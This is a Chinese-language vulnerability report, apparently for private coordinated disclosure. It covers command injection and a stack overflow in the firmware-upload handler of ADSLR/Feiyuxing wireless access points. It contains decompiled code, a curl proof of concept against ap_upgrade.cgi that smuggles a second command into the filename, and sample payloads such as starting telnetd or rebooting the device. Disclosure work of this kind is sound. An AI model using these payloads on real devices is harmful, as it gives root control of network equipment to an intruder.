# 安全漏洞报告 — 飞鱼星/ADSLR 无线 AP 固件上传接口命令注入

**报告日期**：2026-11-08
**报告人**：水哥（waterhunter2000-svg）
**披露意向**：私下报告，90 天协调披露期；可提供完整复现材料与补丁验证

---

## 一、受影响产品

| 项 | 内容 |
|---|---|
| 厂商 | 成都飞鱼星科技股份有限公司（品牌：飞鱼星 / ADSLR） |
| 产品 | HV:MB5E / MB4P / MB8P / MB9E 系列无线 AP |
| 固件来源 | 官网「固件恢复」包（MB4P V3.0，内含 `MB4p/linux.bin`，2023-10-27，OpenWrt Linux 4.4.198 / MIPS） |
| 相关现役固件 | AP 离线升级包 `b-mb4w315-260422-rf65b.bin`（2026-04-22，加密）、G7 中继器 `rd3r-sv1.0.1.260630.bin`（2026-06-30，加密）；与本报告同源代码 |
| 组件 | `/var/html/webserver`（自研 Web API，406KB，MIPS，动态链接 libnvram/libcurl 等） |

> 说明：现役固件为加密容器，无法直接分析；本报告基于同产品线「固件恢复」包中的明文镜像。
> 由于 handware 条件限制，未在真机上完成端到端验证（见第六节），但代码路径已逐行确认。

## 二、漏洞概述

`webserver` 处理 **multipart/form-data 固件上传**时，从请求头 `Content-Disposition: form-data; name="file"; filename="..."` 取出的文件名：

1. 只按 `/` 和 `\` 做截断（防止路径穿越），**不校验 shell 元字符**；
2. 用无长度检查的 `strcpy()` 拷入 **128 字节**栈缓冲区；
3. 直接拼进 shell 命令并执行 `system()`。

因此文件名中的**单引号**可以闭合 `echo 'cmd is: %s'` 的单引号，注入任意命令，以 **root** 执行。

## 三、代码证据

反编译 `webserver` 的上传处理函数（镜像内偏移地址 `0x004130c0`）：

```c
/* 1) 取 filename */
pcVar2 = strstr(pcVar15, "filename=");
pcVar15 = pcVar2 + 10;
pcVar2[9] = '\0';
pcVar2 = strchr(pcVar15, '"');
*pcVar2 = '\0';

/* 2) 只按 '/' 和 '\\' 截断，保留最后一段 */
do {
    pcVar2 = strchr(pcVar15, '\\');
    if (pcVar2 == NULL) {
        pcVar2 = strchr(pcVar15, '/');
        if (pcVar2 == NULL) break;
        *pcVar2 = '\0';
    } else {
        *pcVar2 = '\0';
    }
    pcVar15 = pcVar2 + 1;
} while (pcVar15 != NULL);

/* 3) 无长度检查拷贝 + 拼进 shell */
strcpy(acStack_194, pcVar15);                                  /* acStack_194[128] */
sprintf(acStack_114, "echo 'cmd is: %s'>/tmp/wx", acStack_194);
system(acStack_114);                                            /* root 执行 */
```

上述代码在固件中位于固件升级处理路径（字符串表中相邻的 CGI 名为 `ap_upgrade` / `manual_update`）。

## 四、PoC（认证会话下）

```bash
# 约束：filename 不能含 '/' 或 '\'（会被截断），用无路径命令即可
curl -s -X POST "http://<设备IP>/ap_upgrade.cgi" \
  -H "Cookie: <管理员会话>" \
  -F 'file=@dummy.bin;filename=a'"'"';id>pwn;'"'"''
```

设备侧实际执行：

```sh
echo 'cmd is: a';id>pwn;''>/tmp/wx
```

`id` 以 root 执行（在测试环境中复现输出：`uid=0 gid=0 groups=0`）。

其他等价 payload（均不含斜杠）：

```
a';telnetd;'
a';reboot;'
a';id>pwn;'
```

此外，`strcpy(acStack_194, pcVar15)` 无长度检查，文件名超过 127 字节即可造成栈缓冲区溢出（该函数带 `__stack_chk_guard`，至少可远程触发崩溃）。

## 五、影响

- 持有 Web 管理权限的攻击者可在设备上以 **root** 执行任意命令（`webserver` 以 root 运行）；
- 可进一步读取配置、植入持久化后门、或作为内网跳板；
- 同一 `webserver` 二进制用于同系列多款 AP（MB5E/MB4P/MB8P/MB9E），影响面一致。

## 六、验证状态（如实说明）

| 环节 | 状态 |
|---|---|
| 固件获取与解包 | ✅ 完成（恢复包明文 FIT → OpenWrt initramfs，1316 文件） |
| 代码路径确认 | ✅ 逐行确认（含 `0x004130c0` 反编译） |
| 注入语义验证 | ✅ 按固件代码逐行复刻并在 qemu-mipsel 下执行，确认单引号闭合后 root 执行 |
| 设备端到端 | ❌ 未完成（缺少同型号硬件；M1 环境无法运行厂商 Web 服务栈） |

如贵司需要，我方可提供：反编译片段、镜像 SHA-256、复刻 PoC 源码与运行记录。

## 七、修复建议

1. 文件名做**白名单**校验（`[A-Za-z0-9._-]`），或直接丢弃客户端文件名、由服务端重新生成；
2. 不要把任何请求数据拼进 `system()` 命令行；改用 `execve()` 参数数组，或对参数做严格 `shell_quote`；
3. `strcpy` 改为 `snprintf`/`strncpy` 并检查返回值；
4. 建议同时审查 `webserver` 中其余使用 `system()`/`popen()` 的路径（该二进制共 23 处 sink）。

## 八、联系

- 报告人：waterhunter2000-svg
- 可提供进一步复现细节与复测支持
